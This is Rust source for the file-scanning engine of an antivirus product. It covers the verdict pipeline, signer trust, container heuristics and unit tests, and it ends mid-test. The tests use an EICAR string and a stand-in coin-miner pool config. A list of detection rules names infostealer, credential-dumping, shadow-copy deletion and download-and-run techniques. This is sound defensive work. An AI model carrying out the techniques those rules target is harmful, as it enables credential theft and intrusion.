//! The scanning engine and the verdict pipeline.
//!
//! [`shared`] compiles Al-Khandaq's own rules and the installed Forge pack
//! (if any) the first time it is called, loads the known-bad lists, and
//! caches the result; updates call [`reload`].
//!
//! For each file [`FileScanner::scan_path`] runs, in order:
//! 1. **Path exclusion**: skipped.
//! 2. **Verdict cache**: unchanged since it was found clean under the same
//!    engine version: not read again (see `cache.rs`).
//! 3. Read (bounded by [`ScanOptions::max_size`]), SHA-256, **hash exclusion**.
//! 4. **Known-bad lists**: customer SHA-256 lists, SSL Blacklist certificates.
//! 5. **Known-good skip**: a program signed by Microsoft (embedded or
//!    catalog signature) or a trusted publisher is not scanned further.
//! 6. **YARA-X** (own rules + Forge) and clamd when it runs.
//! 7. **Containers**: members of archives, disk images, installers and
//!    Office files are scanned the same way, within the unpack limits; a
//!    MOTW-bypass container from the internet holding programs is flagged.
//! 8. **Rule exclusions** drop matches; a clean result goes into the cache.
//!
//! Steps 6 (YARA-X) and 7 (unpacking) parse the file's content, so they
//! run in the sandboxed scan worker when one is configured (`worker`): the
//! agent sends the bytes and gets back raw matches and member hashes, which
//! it attributes, checks against the known-bad lists and judges here.
//!
//! Files that cannot be read are [`FileOutcome::Skipped`], never errors.
//! A file the worker could not scan (it crashed or hung) is a report with
//! `timed_out` and `error` set: unconfirmed, never clean.

use std::fs::File;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

use khandaq_core::{CheckError, Domain, Finding, FixRef, Severity, Status};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::cache::{self, FLAG_TRUSTED};
use crate::config::{self, AvConfig, Exclusions};
use crate::ioc::IocSet;
use crate::rules::{self, Confidence, FORGE_NAMESPACE, Meta, RuleInfo, RuleSource, STARTER_NAMESPACE, SourceIndex};
use crate::unpack::{self, Limits};
use crate::updater::PackManifest;
use crate::worker::{self, RawResult, ScanHeader};

/// Per-scan settings.
#[derive(Debug, Clone)]
pub struct ScanOptions {
    pub max_size: u64,
    pub timeout: Duration,
    /// Look inside containers.
    pub archives: bool,
    pub limits: Limits,
    /// Skip programs signed by Microsoft or one of `trusted_publishers`.
    pub skip_trusted: bool,
    pub trusted_publishers: Arc<Vec<String>>,
    pub exclusions: Arc<Exclusions>,
    /// Use (and fill) the verdict cache.
    pub use_cache: bool,
    /// Run scan workers at background priority (scheduled scans).
    pub background: bool,
}

impl Default for ScanOptions {
    /// The plain engine: no cache, no trust skip (tests, one-off rescans).
    fn default() -> Self {
        let mut o = Self::from(&AvConfig::default());
        o.use_cache = false;
        o.skip_trusted = false;
        o
    }
}

impl From<&AvConfig> for ScanOptions {
    fn from(c: &AvConfig) -> Self {
        Self {
            max_size: c.max_file_size(),
            timeout: c.scan_timeout(),
            archives: c.scan_archives,
            limits: Limits::default(),
            skip_trusted: c.skip_trusted_signed,
            trusted_publishers: Arc::new(c.trusted_publishers.clone()),
            exclusions: Arc::new(c.exclusion_set()),
            use_cache: true,
            background: false,
        }
    }
}

/// One rule (or clamd signature, or known-bad entry) that matched a file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Detection {
    /// "yara-x", "clamd", "ioc" or "heuristic".
    pub engine: String,
    #[serde(flatten)]
    pub info: RuleInfo,
    /// The member of a container that matched, e.g. `setup.zip/run.js`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub member: Option<String>,
}

impl Detection {
    /// The user-facing finding for this detection on `path`, with the
    /// attribution evidence rule licences require and a fix to quarantine.
    pub fn finding(&self, check_id: &str, path: &Path, sha256: &str) -> Finding {
        let name = path.file_name().map_or_else(|| path.display().to_string(), |n| n.to_string_lossy().into_owned());
        let i = &self.info;
        let what = match &self.member {
            Some(m) => format!("{name} ({m}) matched {}", i.rule),
            None => format!("{name} matched {}", i.rule),
        };
        let shown = self.member.as_ref().map_or_else(|| name.clone(), |m| format!("{name} ({m})"));
        let mut f = Finding::new(check_id, Domain::Software, i.severity, Status::Fail, what)
            .key("sum.av.detection.matched", &[("file", &shown), ("rule", &i.rule)])
            .evidence("path", path.display())
            .evidence("sha256", sha256)
            .evidence("engine", &self.engine)
            .evidence("rule", &i.rule)
            .evidence("rule_source", &i.source)
            .evidence("rule_author", &i.author)
            .evidence("rule_license", &i.license)
            .evidence("confidence", i.confidence.as_str())
            .remediation("Quarantine the file. It is moved to a locked folder where it cannot run, and can be restored later.")
            .fix(FixRef::new("av.quarantine").arg("path", path.display()).arg("rule", &i.rule).arg("sha256", sha256).arg("kill", "1"));
        if i.confidence == Confidence::Pua {
            f.status = Status::Warn;
        }
        if i.confidence == Confidence::Pua && i.severity == Severity::Info {
            // A heuristic Microsoft Defender (or a known-good hash) cleared:
            // a note, not a problem, and nothing to quarantine.
            f.status = Status::Pass;
            f.fix = None;
            f.remediation = None;
            f.summary = format!("{name} matched {} (heuristic; Microsoft Defender found it clean)", i.rule);
            f = f.key("sum.av.detection.cleared", &[("file", &name), ("rule", &i.rule)]);
            f = f.evidence("note", "A second opinion found this file clean; kept as a note only");
        }
        if let Some(m) = &self.member {
            f = f.evidence("member", m);
        }
        if let Some(d) = &i.description {
            f = f.evidence("rule_description", d);
        }
        if let Some(u) = &i.source_url {
            f = f.reference(u.clone());
        }
        f
    }

    pub fn severity(&self) -> Severity {
        self.info.severity
    }
}

/// A detection made by the pipeline itself (containers, bombs).
pub fn heuristic(rule: &str, description: &str, confidence: Confidence, severity: Severity) -> Detection {
    Detection {
        engine: "heuristic".into(),
        info: RuleInfo {
            rule: rule.into(),
            namespace: STARTER_NAMESPACE.into(),
            severity,
            confidence,
            author: "Al-Khandaq".into(),
            source: RuleSource::starter().label(),
            source_url: None,
            license: "GPL-3.0-only".into(),
            description: Some(description.into()),
        },
        member: None,
    }
}

/// A file that was read and scanned (or recognised from the cache).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FileReport {
    pub path: PathBuf,
    pub size: u64,
    /// Empty when the verdict came from the cache (the file was not read).
    pub sha256: String,
    pub detections: Vec<Detection>,
    /// YARA-X hit the time limit; the file counts as scanned but unconfirmed.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub timed_out: bool,
    /// Clean verdict from the cache.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub cached: bool,
    /// Verified signer of a program ("Microsoft Windows (catalog)").
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signer: Option<String>,
    /// Skipped as a trusted publisher's program.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub trusted: bool,
    /// Mark of the Web zone (3 Internet, 4 Restricted), Windows only.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub zone: Option<u8>,
    /// What unpacking found, for containers.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub unpacked: Option<unpack::Summary>,
    /// The content scan failed (the scan worker crashed or hung on this file).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

impl FileReport {
    pub fn clean(path: &Path, size: u64, sha256: String) -> Self {
        Self {
            path: path.to_path_buf(),
            size,
            sha256,
            detections: Vec::new(),
            timed_out: false,
            cached: false,
            signer: None,
            trusted: false,
            zone: None,
            unpacked: None,
            error: None,
        }
    }

    /// The most confident detection's tier.
    pub fn confidence(&self) -> Option<Confidence> {
        self.detections.iter().map(|d| d.info.confidence).max()
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "result", rename_all = "snake_case")]
pub enum FileOutcome {
    Scanned(FileReport),
    Skipped { path: PathBuf, reason: String },
}

/// Compiled rules plus how to attribute them.
///
/// The rules are kept serialized, the form a scan worker loads. Compiled
/// rules in memory cost about three times the serialized size in YARA-X's
/// compiler output (about 50 MB against 6 MB for the core pack), and in the
/// default `require` mode the agent never scans with them. They are
/// deserialized here only for the first in-process scan (`prefer` without a
/// worker, `off`, tests), and kept from then on.
pub struct Engine {
    serialized: Arc<Vec<u8>>,
    /// In-process rules, made from `serialized` on first use; `None` if
    /// that failed (logged; those scans report an error).
    local: OnceLock<Option<yara_x::Rules>>,
    sources: SourceIndex,
    rule_count: usize,
    pack: Option<PackManifest>,
    clamd: Option<crate::clamav::Clamd>,
    iocs: IocSet,
    /// Rules + known-bad lists, for the verdict cache.
    version: u32,
    /// The rules alone: which workers can be reused.
    rules_version: u32,
}

impl std::fmt::Debug for Engine {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Engine")
            .field("rule_count", &self.rule_count)
            .field("pack", &self.pack)
            .field("version", &self.version)
            .finish_non_exhaustive()
    }
}

/// External variables every rule may use; set per file.
pub(crate) const GLOBALS: [&str; 3] = ["filename", "filepath", "extension"];

impl Engine {
    /// Compiles the own rules plus `forge` (an already licence-filtered
    /// Forge pack). A Forge pack that fails to compile is left out, so the
    /// own rules always work.
    pub fn compile(forge: Option<(&str, SourceIndex)>) -> Result<Self, String> {
        let build = |forge: Option<&str>| -> Result<yara_x::Rules, String> {
            let mut c = yara_x::Compiler::new();
            c.relaxed_re_syntax(true);
            for g in GLOBALS {
                c.define_global(g, "").map_err(|e| e.to_string())?;
            }
            c.new_namespace(STARTER_NAMESPACE);
            for (file, text) in rules::own_rules() {
                c.add_source(yara_x::SourceCode::from(text.as_str()).with_origin(*file)).map_err(|e| format!("{file}: {e}"))?;
            }
            if let Some(text) = forge {
                c.new_namespace(FORGE_NAMESPACE);
                c.add_source(yara_x::SourceCode::from(text).with_origin("yara-rules-core.yar")).map_err(|e| e.to_string())?;
            }
            Ok(c.build())
        };
        let (rules, sources, forge_text) = match forge {
            Some((text, index)) => match build(Some(text)) {
                Ok(r) => (r, index, text),
                Err(e) => {
                    tracing::warn!("downloaded rule pack does not compile, using the own rules only: {e}");
                    (build(None)?, SourceIndex::new(), "")
                }
            },
            None => (build(None)?, SourceIndex::new(), ""),
        };
        let rule_count = rules.iter().count();
        let serialized = Arc::new(rules.serialize().map_err(|e| format!("cannot serialize the rules: {e}"))?);
        drop(rules);
        let mut parts: Vec<&[u8]> = rules::own_rules().iter().map(|(_, t)| t.as_bytes()).collect();
        parts.push(forge_text.as_bytes());
        let version = cache::fnv1a(&parts);
        Ok(Self {
            serialized,
            local: OnceLock::new(),
            sources,
            rule_count,
            pack: None,
            clamd: None,
            iocs: IocSet::default(),
            version,
            rules_version: version,
        })
    }

    /// Own rules + the live content bundle's rules (else the fallback pack
    /// under [`config::rules_dir`]) + known-bad lists + clamd if running.
    pub fn load(cfg: &AvConfig) -> Result<Self, String> {
        let content = crate::content::content_dir();
        let installed = crate::content::active_rules(&content).or_else(|| crate::updater::installed(&config::rules_dir()));
        let mut engine = match &installed {
            Some((manifest, text)) => {
                let f = rules::filter_forge(text, cfg.allow_copyleft_rules, cfg.allow_noncommercial_rules, cfg.allow_unspecified_rules);
                let mut e = Self::compile(Some((&f.text, f.index)))?;
                if !e.sources.is_empty() {
                    e.pack = Some(manifest.clone());
                }
                e
            }
            None => Self::compile(None)?,
        };
        engine.set_iocs(IocSet::load_with(crate::content::active_iocs(&content).as_deref(), &config::iocs_dir()));
        engine.clamd = crate::clamav::Clamd::detect();
        Ok(engine)
    }

    pub fn set_iocs(&mut self, iocs: IocSet) {
        self.version = cache::fnv1a(&[&self.version.to_le_bytes(), &iocs.version.to_le_bytes()]);
        self.iocs = iocs;
    }

    pub fn iocs(&self) -> &IocSet {
        &self.iocs
    }

    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    pub fn version(&self) -> u32 {
        self.version
    }

    /// The installed rule pack, if one compiled.
    pub fn pack(&self) -> Option<&PackManifest> {
        self.pack.as_ref()
    }

    pub fn has_clamd(&self) -> bool {
        self.clamd.is_some()
    }

    /// The compiled rules as bytes, as the scan worker loads them.
    pub fn serialized_rules(&self) -> Result<Arc<Vec<u8>>, String> {
        Ok(Arc::clone(&self.serialized))
    }

    /// The rules for scanning in this process, deserialized on first use.
    fn local_rules(&self) -> Option<&yara_x::Rules> {
        self.local
            .get_or_init(|| {
                yara_x::Rules::deserialize(&self.serialized[..])
                    .map_err(|e| tracing::error!(error = %e, "cannot load the rules for in-process scanning"))
                    .ok()
            })
            .as_ref()
    }

    /// Whether the rules have been loaded for in-process scanning (tests).
    #[cfg(test)]
    fn has_local_rules(&self) -> bool {
        self.local.get().is_some()
    }

    pub fn scanner(&self, opts: ScanOptions) -> FileScanner<'_> {
        // Trust and unpacking change verdicts, so they are part of the cache key.
        let trusted = opts.trusted_publishers.join("\n");
        let flags = [u8::from(opts.archives), u8::from(opts.skip_trusted)];
        let version = cache::fnv1a(&[&self.version.to_le_bytes(), &flags, trusted.as_bytes()]);
        FileScanner { engine: self, local: None, lease: worker::Lease::default(), opts, version }
    }
}

/// Scans files one after another, reusing one scan worker (or, without
/// one, one in-process YARA-X scanner).
pub struct FileScanner<'e> {
    engine: &'e Engine,
    /// In-process scanner, made only when no worker is used.
    local: Option<yara_x::Scanner<'e>>,
    lease: worker::Lease,
    opts: ScanOptions,
    version: u32,
}

/// A program whose signature `trust::signer` can check: a PE file, or a
/// Mach-O file on macOS.
fn is_signed_kind(data: &[u8]) -> bool {
    is_pe(data) || (cfg!(target_os = "macos") && crate::trust::is_macho(data))
}

/// Reading a cloud placeholder (OneDrive "online-only") would download it.
#[cfg(windows)]
fn is_cloud_only(m: &std::fs::Metadata) -> bool {
    use std::os::windows::fs::MetadataExt;
    /// FILE_ATTRIBUTE_RECALL_ON_DATA_ACCESS.
    const RECALL_ON_DATA_ACCESS: u32 = 0x0040_0000;
    m.file_attributes() & RECALL_ON_DATA_ACCESS != 0
}

#[cfg(not(windows))]
fn is_cloud_only(_: &std::fs::Metadata) -> bool {
    false
}

pub(crate) fn is_pe(data: &[u8]) -> bool {
    data.len() > 0x40 && data.starts_with(b"MZ")
}

impl FileScanner<'_> {
    /// The whole pipeline for one file. Never fails: problems become `Skipped`.
    pub fn scan_path(&mut self, path: &Path) -> FileOutcome {
        let skipped = |reason: String| FileOutcome::Skipped { path: path.to_path_buf(), reason };
        if self.opts.exclusions.path(path) {
            return skipped("excluded".into());
        }
        let mut file = match File::open(path) {
            Ok(f) => f,
            Err(e) => return skipped(format!("cannot open: {e}")),
        };
        let size = match file.metadata() {
            Ok(m) if !m.is_file() => return skipped("not a regular file".into()),
            Ok(m) if is_cloud_only(&m) => return skipped("cloud-only file, not on this computer".into()),
            Ok(m) if m.len() > self.opts.max_size => {
                return skipped(format!("larger than {} MB", self.opts.max_size / (1024 * 1024)));
            }
            Ok(m) => m.len(),
            Err(e) => return skipped(format!("cannot stat: {e}")),
        };
        let ident = if self.opts.use_cache { cache::identify(&file) } else { None };
        if let Some((key, state)) = ident
            && let Some(flags) = cache::shared().get(key, state, self.version)
        {
            let mut r = FileReport::clean(path, size, String::new());
            r.cached = true;
            r.trusted = flags & FLAG_TRUSTED != 0;
            return FileOutcome::Scanned(r);
        }
        let mut data = Vec::new();
        if let Err(e) = (&mut file).take(self.opts.max_size + 1).read_to_end(&mut data) {
            return skipped(format!("cannot read: {e}"));
        }
        drop(file);
        if data.len() as u64 > self.opts.max_size {
            return skipped(format!("larger than {} MB", self.opts.max_size / (1024 * 1024)));
        }
        let report = self.scan_file_bytes(path, &data);
        if report.sha256.is_empty() {
            return skipped("excluded (hash)".into());
        }
        if let Some((key, state)) = ident {
            let mut c = cache::shared();
            if report.detections.is_empty() && !report.timed_out {
                c.put_clean(key, state, self.version, if report.trusted { FLAG_TRUSTED } else { 0 });
            } else {
                c.forget(key);
            }
        }
        FileOutcome::Scanned(report)
    }

    /// Steps 3–8 of the pipeline on bytes read from `path`. A hash
    /// exclusion returns a report with an empty `sha256`.
    pub fn scan_file_bytes(&mut self, path: &Path, data: &[u8]) -> FileReport {
        let sha256 = sha256_hex(data);
        if self.opts.exclusions.hash(&sha256) {
            return FileReport::clean(path, data.len() as u64, String::new());
        }
        let mut report = FileReport::clean(path, data.len() as u64, sha256);
        if crate::trust::is_own_binary(&report.sha256) {
            report.trusted = true;
            return report;
        }
        report.zone = crate::motw::zone(path);
        report.detections.extend(self.engine.iocs.file_hash(&report.sha256));
        if is_pe(data) {
            report.detections.extend(self.engine.iocs.embedded_cert(data));
        }
        if self.opts.skip_trusted
            && is_signed_kind(data)
            && report.detections.is_empty()
            && let Some(s) = crate::trust::signer(path)
        {
            report.signer = Some(s.label());
            if crate::trust::is_trusted(&s, &self.opts.trusted_publishers) {
                report.trusted = true;
                return report;
            }
        }
        let raw = self.content(path, data, self.opts.archives);
        report.timed_out = raw.timed_out;
        report.error = raw.error.clone();
        report.detections.extend(self.detections_from(&raw));
        if let Some(clamd) = &self.engine.clamd
            && let Ok(Some(signature)) = clamd.scan(data)
        {
            report.detections.push(crate::clamav::detection(&signature));
        }
        if let Some(summary) = raw.unpacked {
            self.container_heuristics(&mut report, summary);
        }
        let ex = &self.opts.exclusions;
        report.detections.retain(|d| !ex.rule(&d.info.rule));
        if is_own_noise_path(path) {
            report.detections.retain(|d| !SELF_NOISY_RULES.contains(&d.info.rule.as_str()));
        }
        if is_signed_kind(data) && !report.detections.is_empty() && report.signer.is_none() {
            report.signer = crate::trust::signer(path).map(|s| s.label());
        }
        // A validly signed program only lowers our own heuristics, never a malware rule.
        if report.signer.is_some() {
            for d in &mut report.detections {
                if d.info.namespace == STARTER_NAMESPACE && d.info.confidence == Confidence::Suspicious {
                    d.info.confidence = Confidence::Pua;
                    d.info.severity = Severity::Low;
                }
            }
        }
        report
    }

    /// YARA-X (and, with `archives`, unpacking) on `data`: in the worker
    /// when one is configured, else here.
    fn content(&mut self, path: &Path, data: &[u8], archives: bool) -> RawResult {
        let header = ScanHeader {
            name: path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default(),
            full: path.to_string_lossy().into_owned(),
            archives,
            limits: self.opts.limits,
            member_certs: self.engine.iocs.has_certs(),
            background: self.opts.background,
        };
        let engine = self.engine;
        match self.lease.scan(engine.rules_version, &|| engine.serialized_rules(), self.opts.timeout, &header, data) {
            worker::Scanned::Done(raw) => raw,
            worker::Scanned::Fallback => {
                if self.local.is_none() {
                    let Some(rules) = engine.local_rules() else { return RawResult::failed("the rules could not be loaded") };
                    let mut s = yara_x::Scanner::new(rules);
                    s.set_timeout(self.opts.timeout);
                    self.local = Some(s);
                }
                worker::content_scan(self.local.as_mut().expect("set above"), &header, data)
            }
        }
    }

    /// Attributes raw matches and checks member hashes against the known-bad lists.
    fn detections_from(&self, raw: &RawResult) -> Vec<Detection> {
        let mut out: Vec<Detection> = raw
            .matches
            .iter()
            .map(|m| Detection {
                engine: "yara-x".into(),
                info: rules::rule_info(&m.rule, &m.namespace, &m.meta, &self.engine.sources),
                member: m.member.clone(),
            })
            .collect();
        let iocs = &self.engine.iocs;
        let tagged = |d: Option<Detection>, member: &str| {
            d.map(|mut d| {
                d.member = Some(member.to_string());
                d
            })
        };
        for (member, sha) in &raw.member_sha256 {
            out.extend(tagged(iocs.file_hash(sha), member));
        }
        // Our own programs inside an installer or archive of this build.
        let own: Vec<&str> =
            raw.member_sha256.iter().filter(|(_, sha)| crate::trust::is_own_binary(sha)).map(|(m, _)| m.as_str()).collect();
        out.retain(|d| d.member.as_deref().is_none_or(|m| !own.contains(&m)));
        for (member, sha1) in &raw.member_certs {
            out.extend(tagged(iocs.cert_sha1_hex(sha1), member));
        }
        out
    }

    /// Members' detections and the container heuristics alone (tests).
    #[cfg(test)]
    fn scan_members(&mut self, report: &mut FileReport, data: &[u8]) {
        let path = report.path.clone();
        let raw = self.content(&path, data, true);
        report.detections.extend(self.detections_from(&raw).into_iter().filter(|d| d.member.is_some()));
        if let Some(summary) = raw.unpacked {
            self.container_heuristics(report, summary);
        }
    }

    /// Heuristics on what unpacking found.
    fn container_heuristics(&mut self, report: &mut FileReport, summary: unpack::Summary) {
        if summary.kind.is_none() {
            return;
        }
        if summary.bomb {
            report.detections.push(heuristic(
                "KQ_Decompression_Bomb",
                "Archive that expands to far more data than it stores (a decompression bomb), often used to stop scanners",
                Confidence::Suspicious,
                Severity::Medium,
            ));
        }
        let from_internet = report.zone.is_some_and(|z| z >= 3);
        if let Some(kind) = summary.kind
            && from_internet
            && kind.bypasses_motw()
            && !summary.risky.is_empty()
        {
            report.detections.push(heuristic(
                "KQ_MOTW_Bypass_Container",
                &format!(
                    "Downloaded {} that holds programs or scripts ({}); files inside it lose the internet warning when opened",
                    kind.as_str(),
                    summary.risky.iter().take(3).cloned().collect::<Vec<_>>().join(", ")
                ),
                Confidence::Suspicious,
                Severity::Medium,
            ));
        }
        if from_internet && summary.encrypted > 0 && !summary.risky.is_empty() {
            report.detections.push(heuristic(
                "KQ_Encrypted_Archive_With_Program",
                "Downloaded password-protected archive holding programs or scripts, a common way to slip malware past scanners",
                Confidence::Suspicious,
                Severity::Medium,
            ));
        }
        report.unpacked = Some(summary);
    }

    /// Rules, known-bad lists and clamd on bytes already read from `path`
    /// (the path only feeds the `filename`/`extension` variables and the
    /// report). No trust skip, no unpacking, no exclusions: the plain engine,
    /// for block-before-run and tests.
    pub fn scan_bytes(&mut self, path: &Path, data: &[u8]) -> FileReport {
        let mut report = FileReport::clean(path, data.len() as u64, sha256_hex(data));
        report.detections.extend(self.engine.iocs.file_hash(&report.sha256));
        let raw = self.content(path, data, false);
        report.detections.extend(self.detections_from(&raw));
        report.timed_out = raw.timed_out;
        report.error = raw.error;
        if let Some(clamd) = &self.engine.clamd
            && let Ok(Some(signature)) = clamd.scan(data)
        {
            report.detections.push(crate::clamav::detection(&signature));
        }
        report
    }
}

pub(crate) fn meta_value(v: yara_x::MetaValue<'_>) -> Meta {
    match v {
        yara_x::MetaValue::String(s) => Meta::Str(s.to_string()),
        yara_x::MetaValue::Integer(i) => Meta::Int(i),
        other => Meta::Other(format!("{other:?}")),
    }
}

/// Rules whose strings Al-Khandaq itself carries (rule sources, the engine in
/// memory): they are never reported on Al-Khandaq's own files or dumps.
pub const SELF_NOISY_RULES: &[&str] = &[
    "KQ_Coin_Miner_Config",
    "KQ_Infostealer_Browser_Data_Script",
    "KQ_Infostealer_Data_Exfil",
    "KQ_Infostealer_Multi_Target",
    "KQ_Credential_Dump_Tool",
    "KQ_Credential_Dump_LSASS",
    "KQ_Credential_Dump_Registry_Hive",
    "KQ_Script_Persistence_With_Payload",
    "KQ_Script_WMI_Event_Persistence",
    "KQ_Script_Shadow_Copy_Delete",
    "KQ_LOLBin_Proxy_Execution",
    "KQ_MSBuild_Inline_Code_Loader",
    "KQ_Script_Download_And_Run",
    "KQ_PowerShell_Obfuscated_Loader",
    "KQ_JS_WSF_Obfuscated_Dropper",
];

/// Al-Khandaq's install folder, its data folder (rule sources, quarantine,
/// scan logs) and crash dumps of its programs (the scan worker holds the
/// rules in memory, so a dump of it matches them).
///
/// Only folders only we control, and dump names that cannot run. Do not add
/// file names or project folders (`rules.rs`, `.claude/worktrees`): anyone can
/// copy those, and a miner would hide behind them. Our source and build
/// output do not need it, because the rules' file-type gates already skip
/// them and [`crate::scan::review_records`] clears matches kept from before.
pub fn is_own_noise_path(path: &Path) -> bool {
    let mut dirs = vec![config::data_dir()];
    if let Some(dir) = std::env::current_exe().ok().and_then(|e| e.parent().map(Path::to_path_buf)) {
        dirs.push(dir);
    }
    if dirs.iter().any(|d| crate::scan::is_within(path, d)) {
        return true;
    }
    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
    // `.core` or `.core.<pid>` at the end: `khandaq.core.exe` is a program, not a dump.
    let core = name.ends_with(".core")
        || name.rsplit_once(".core.").is_some_and(|(_, pid)| !pid.is_empty() && pid.bytes().all(|b| b.is_ascii_digit()));
    name.starts_with("khandaq") && (name.ends_with(".dmp") || core)
}

pub fn sha256_hex(data: &[u8]) -> String {
    let digest = Sha256::digest(data);
    digest.iter().map(|b| format!("{b:02x}")).collect()
}

/// SHA-256 of a file, streamed.
pub fn sha256_file(path: &Path) -> std::io::Result<String> {
    let mut file = File::open(path)?;
    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 64 * 1024];
    loop {
        let n = file.read(&mut buf)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Ok(hasher.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

static SHARED: Mutex<Option<Arc<Engine>>> = Mutex::new(None);

/// The process-wide engine, compiled on first use.
pub fn shared() -> Result<Arc<Engine>, CheckError> {
    let mut slot = SHARED.lock().unwrap_or_else(|e| e.into_inner());
    if let Some(e) = slot.as_ref() {
        return Ok(Arc::clone(e));
    }
    let engine = Arc::new(Engine::load(&AvConfig::load()).map_err(CheckError::Other)?);
    *slot = Some(Arc::clone(&engine));
    Ok(engine)
}

/// Drops the cached engine so the next [`shared`] call recompiles (after a rules or list update).
pub fn reload() {
    *SHARED.lock().unwrap_or_else(|e| e.into_inner()) = None;
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::config::{Exclusion, ExclusionKind};

    /// The EICAR test string, assembled at runtime so this source file is not
    /// itself detected. Only ever written inside a temp dir.
    pub fn eicar() -> Vec<u8> {
        crate::selftest::eicar()
    }

    pub fn starter() -> Engine {
        Engine::compile(None).expect("own rules compile")
    }

    fn miner_text() -> Vec<u8> {
        // Assembled so this source file does not itself match.
        format!("{{\"url\": \"stratum{}tcp://pool:3333\", \"donate-{}\": 1}}", "+", "level").into_bytes()
    }

    /// Round 1 #5 / round 2 §3: the coin-miner rule only on config, script
    /// and program types, and never on our own folders or worker dumps.
    #[test]
    fn coin_miner_rule_is_limited_to_config_types_and_foreign_paths() {
        let e = starter();
        let hit = |name: &str| {
            let dir = tempfile::tempdir().unwrap();
            let p = dir.path().join(name);
            let mut s = e.scanner(ScanOptions::default());
            s.scan_file_bytes(&p, &miner_text()).detections.iter().any(|d| d.info.rule == "KQ_Coin_Miner_Config")
        };
        assert!(hit("config.json"));
        assert!(hit("start.bat"));
        for name in ["khandaq-scripts.yar", "rules.rs", "notes.txt", "scan-worker.dmp"] {
            assert!(!hit(name), "{name}");
        }
        let mut pe = b"MZ".to_vec();
        pe.extend(miner_text());
        let mut s = e.scanner(ScanOptions::default());
        assert!(s.scan_bytes(Path::new("xmrig.bin"), &pe).detections.iter().any(|d| d.info.rule == "KQ_Coin_Miner_Config"));
        // Our own data folder and worker crash dumps are skipped.
        let own = config::data_dir().join("rules").join("config.json");
        let mut s = e.scanner(ScanOptions::default());
        assert!(s.scan_file_bytes(&own, &miner_text()).detections.is_empty());
        // Forward slashes: Linux and macOS read a backslash path as one file name.
        assert!(is_own_noise_path(Path::new("/Users/u/AppData/Local/CrashDumps/khandaq-scan-worker.exe.1234.dmp")));
        assert!(!is_own_noise_path(Path::new("/Users/u/Downloads/config.json")));
    }

    /// A miner cannot hide by borrowing the name of one of our files.
    #[test]
    fn a_real_miner_is_found_whatever_name_it_copies() {
        let e = starter();
        let hit = |path: &str| {
            let mut s = e.scanner(ScanOptions::default());
            s.scan_file_bytes(Path::new(path), &miner_text()).detections.iter().any(|d| d.info.rule == "KQ_Coin_Miner_Config")
        };
        assert!(hit(r"C:\Users\u\AppData\Local\Temp\claude\scratchpad\miner.bat"), "the deliberate sample is still found");
        assert!(hit(r"C:\work\.claude\worktrees\x\crates\khandaq-av\rules\config.json"), "a project-like folder is no cover");
        let mut pe = b"MZ".to_vec();
        pe.extend(miner_text());
        for name in [r"C:\Temp\rules.rs.exe", r"C:\Temp\khandaq.core.exe", r"C:\Temp\khandaq-scan-worker.exe", r"C:\Temp\own_rules.exe"] {
            let mut s = e.scanner(ScanOptions::default());
            let found = s.scan_file_bytes(Path::new(name), &pe).detections.iter().any(|d| d.info.rule == "KQ_Coin_Miner_Config");
            assert!(found, "{name}");
        }
    }

    #[test]
    fn only_real_dump_names_are_own_noise() {
        for name in ["/d/khandaq-scan-worker.exe.1234.dmp", "/var/crash/khandaq-agent.core", "/var/crash/khandaq-agent.core.4711"] {
            assert!(is_own_noise_path(Path::new(name)), "{name}");
        }
        for name in ["/d/khandaq.core.exe", "/d/khandaq.core.1.bat", "/d/rules.rs", "/d/khandaq-scripts.yar", "/d/config.dmp"] {
            assert!(!is_own_noise_path(Path::new(name)), "{name}");
        }
    }

    /// Session 3B: the engine holds the rules serialized; they are loaded
    /// for in-process scanning only by the first scan that runs here, and
    /// workers get the very bytes the engine holds (no copy per worker).
    #[test]
    fn rules_load_in_process_only_for_the_first_local_scan() {
        let e = starter();
        assert!(!e.has_local_rules(), "compiling keeps no in-process rules");
        let bytes = e.serialized_rules().unwrap();
        assert!(Arc::ptr_eq(&bytes, &e.serialized_rules().unwrap()));
        assert!(yara_x::Rules::deserialize(&bytes[..]).unwrap().iter().count() == e.rule_count());
        // Tests run without a scan worker: this scan falls back to here.
        let mut s = e.scanner(ScanOptions::default());
        assert_eq!(s.scan_bytes(Path::new("eicar.com"), &eicar()).detections.len(), 1);
        assert!(e.has_local_rules());
    }

    #[test]
    fn own_rules_compile_with_attribution() {
        let e = starter();
        assert!(e.rule_count() >= 4, "{}", e.rule_count());
    }

    #[test]
    fn detects_eicar_and_reports_hash() {
        let e = starter();
        let mut s = e.scanner(ScanOptions::default());
        let r = s.scan_bytes(Path::new("eicar.com"), &eicar());
        assert_eq!(r.detections.len(), 1);
        let d = &r.detections[0];
        assert_eq!(d.info.rule, "KQ_EICAR_Test_File");
        assert_eq!(d.info.severity, Severity::Critical);
        assert_eq!(d.info.confidence, Confidence::Malicious);
        assert_eq!(d.info.license, "GPL-3.0-only");
        assert_eq!(d.info.author, "Al-Khandaq");
        assert_eq!(r.sha256, "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f");

